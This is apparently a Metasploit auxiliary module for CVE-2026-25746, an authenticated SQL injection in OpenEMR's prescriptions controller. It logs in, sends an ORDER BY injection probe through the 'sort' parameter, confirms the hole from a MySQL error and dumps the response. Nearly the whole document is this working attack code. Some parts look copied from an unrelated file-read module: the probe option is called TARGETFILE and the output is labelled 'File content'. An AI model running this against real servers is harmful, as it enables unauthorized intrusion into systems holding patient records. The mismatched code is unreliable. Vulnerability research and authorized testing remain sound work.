##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Authenticated SQL Injection in controller.php sort Parameter',
        'Description' => %q{
          Authenticated SQL injection in OpenEMR prior to 8.0.0 (CVE-2026-25746). The
          prescriptions controller reached via /controller.php builds an ORDER BY clause
          from the 'sort' request parameter and concatenates it into the query after only
          add_escape_custom() string escaping, which does not protect an ORDER BY context.
          An authenticated user with the standard patients/rx ACL can inject SQL. The
          documented error probe yields a MySQL syntax error, confirming injection.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25746']
        ],
        'DisclosureDate' => 'Jan 01, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'ORDER BY error-probe payload for the sort parameter', '"'])
      ]
    )
  end

  def login
    print_status("Authenticating as '#{datastore['USERNAME']}'...")

    auth_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => auth_uri,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from the target during authentication')
      return nil
    end

    fail_markers = [
      'login_screen.php',
      'login_screen.php?error=1',
      'Invalid username or password'
    ]

    if fail_markers.any? { |m| res.body.to_s.include?(m) }
      print_error('Authentication failed - check USERNAME/PASSWORD/SITE')
      return nil
    end

    cookie = res.get_cookies
    if cookie.nil? || cookie.empty?
      print_error('Authentication did not return a session cookie')
      return nil
    end

    print_good('Authentication succeeded')
    cookie
  end

  def run
    cookie = login
    return if cookie.nil?

    print_status('Sending SQL injection probe via the sort parameter...')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'controller.php'),
      'cookie' => cookie,
      'vars_get' => {
        'prescription' => '',
        'list' => '',
        'id' => '1',
        'sort' => datastore['TARGETFILE']
      }
    )

    unless res
      print_error('No response from the target to the injection request')
      return
    end

    body = res.body.to_s
    confirm_pattern = 'You have an error in your SQL syntax'

    unless body.include?(confirm_pattern)
      print_error('Target does not appear vulnerable - SQL error pattern not found')
      return
    end

    print_good('Target is vulnerable to SQL injection (CVE-2026-25746)')

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      refs: references
    )

    print_good('[+] File content:')
    print_line(body)
  end
end
